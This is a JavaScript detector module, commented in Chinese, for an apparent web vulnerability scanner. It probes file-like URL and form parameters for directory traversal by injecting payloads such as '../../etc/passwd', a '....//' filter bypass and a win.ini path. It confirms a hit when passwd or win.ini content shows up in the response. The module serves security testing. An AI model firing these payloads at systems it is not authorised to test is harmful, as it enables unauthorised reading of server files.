// detectors/traversal.js —— 任意文件读取 / 目录遍历（参数名驱动 · 回显判定）
// 只对「目标报文里真实存在的文件类参数」注入相对路径载荷，命中特征串即确认，不做盲猜。

import { parseQueryPairs, buildQuery, headerValue, matchLine } from "../lib/http.js";

export const meta = {
  id: "traversal",
  name: "任意文件读取 / 目录遍历",
  order: 30,
  tech: "通用",
  techId: "common",
  summary: "只对报文里真实存在的文件类参数注入 ../../etc/passwd 等，靠回显特征判定",
};

const PARAM_RE = /(file|filename|file_?path|path|dir|folder|download|doc|document|src|source|template|attach|attachment|img|image|log|load|include|read)/i;
const SIG_PASSWD = /root:[^:\r\n]{0,32}:0:0:/;
const SIG_WIN = /\[(extensions|fonts|mci extensions)\]/i;

const PAYLOADS = [
  { label: "unix 相对路径", val: "../../../../../../etc/passwd", sig: SIG_PASSWD, sigName: "passwd" },
  { label: "....// 过滤绕过", val: "....//....//....//....//....//etc/passwd", sig: SIG_PASSWD, sigName: "passwd" },
  { label: "windows win.ini", val: "..\\..\\..\\..\\..\\windows\\win.ini", sig: SIG_WIN, sigName: "win.ini" },
];

// 收集可作为注入点的文件类参数（query + urlencoded form body），最多 4 个
export function candidateParams(target) {
  const out = [];
  const seen = {};
  const push = function (where, pairs) {
    for (let i = 0; i < pairs.length; i++) {
      const name = String(pairs[i][0] || "");
      if (!name || seen[name.toLowerCase()]) continue;
      if (out.length >= 4) return;
      if (!PARAM_RE.test(name)) continue;
      seen[name.toLowerCase()] = 1;
      out.push({ where: where, index: i, name: name });
    }
  };
  push("query", parseQueryPairs(target.query || ""));
  const ct = headerValue(target.headers || [], "content-type").toLowerCase();
  if (/application\/x-www-form-urlencoded/.test(ct) && String(target.method || "").toUpperCase() !== "GET" && target.body) {
    push("body", parseQueryPairs(target.body));
  }
  return out;
}

export function applicable(target) {
  const cands = candidateParams(target);
  if (!cands.length) {
    return { ok: false, reason: "URL/表单参数名未命中文件类关键字（file/path/download/src…），无注入点可测" };
  }
  return {
    ok: true,
    reason: "候选参数：" + cands.map(function (c) { return c.name; }).join(", ") + "（最多 4 个 × 3 载荷）",
  };
}

export async function run(env) {
  const t = env.target;
  const findings = [];
  const notes = [];
  const cands = candidateParams(t);
  if (!cands.length) return { findings, notes };

  const base = await env.send({});
  const baseBody = base.ok ? base.body || "" : "";
  if (!base.ok) notes.push("基线请求失败（" + (base.error || "HTTP " + base.status) + "），仍继续探测");

  const total = cands.length * PAYLOADS.length;
  let count = 0;
  let done = false;

  for (let ci = 0; ci < cands.length; ci++) {
    const c = cands[ci];
    for (let pi = 0; pi < PAYLOADS.length; pi++) {
      if (env.cancelled() || done) break;
      const p = PAYLOADS[pi];
      count++;
      env.progress(count, total, "参数 " + c.name + " → " + p.sigName);
      // 基线本身就命中该特征（例如该接口原本就返回 /etc/passwd）→ 不算本次注入造成
      if (base.ok && p.sig.test(baseBody)) continue;

      let r = null;
      if (c.where === "query") {
        const pairs = parseQueryPairs(t.query || "");
        if (c.index >= pairs.length) continue;
        pairs[c.index][1] = p.val;
        r = await env.send({ query: buildQuery(pairs) });
      } else {
        const pairs = parseQueryPairs(t.body || "");
        if (c.index >= pairs.length) continue;
        pairs[c.index][1] = p.val;
        r = await env.send({ body: buildQuery(pairs) });
      }
      if (!r || !r.ok) continue;
      if (p.sig.test(r.body || "")) {
        done = true;
        findings.push({
          detector: meta.id,
          detectorName: meta.name,
          severity: "high",
          confidence: "confirmed",
          title: "任意文件读取（参数 " + c.name + "）",
          detail:
            "参数 " +
            c.name +
            " 注入相对路径载荷「" +
            p.val +
            "」后，响应正文出现 " +
            p.sigName +
            " 内容，说明该参数可目录遍历读取服务器本地文件（" +
            String(t.url || "") +
            "）。",
          evidence: "注入点：" + (c.where === "query" ? "query" : "form body") + " 参数 " + c.name + "\n载荷：" + p.val + "\n响应片段：" + matchLine(r.body || "", p.sig, 240),
        });
        break;
      }
    }
    if (done) break;
  }

  if (!findings.length) {
    notes.push(
      "目录遍历探测无命中：测试 " +
        count +
        " 次（参数 " +
        cands.map(function (c) { return c.name; }).join(", ") +
        " × " +
        PAYLOADS.length +
        " 个载荷，已排除基线已命中）"
    );
  }
  return { findings, notes };
}
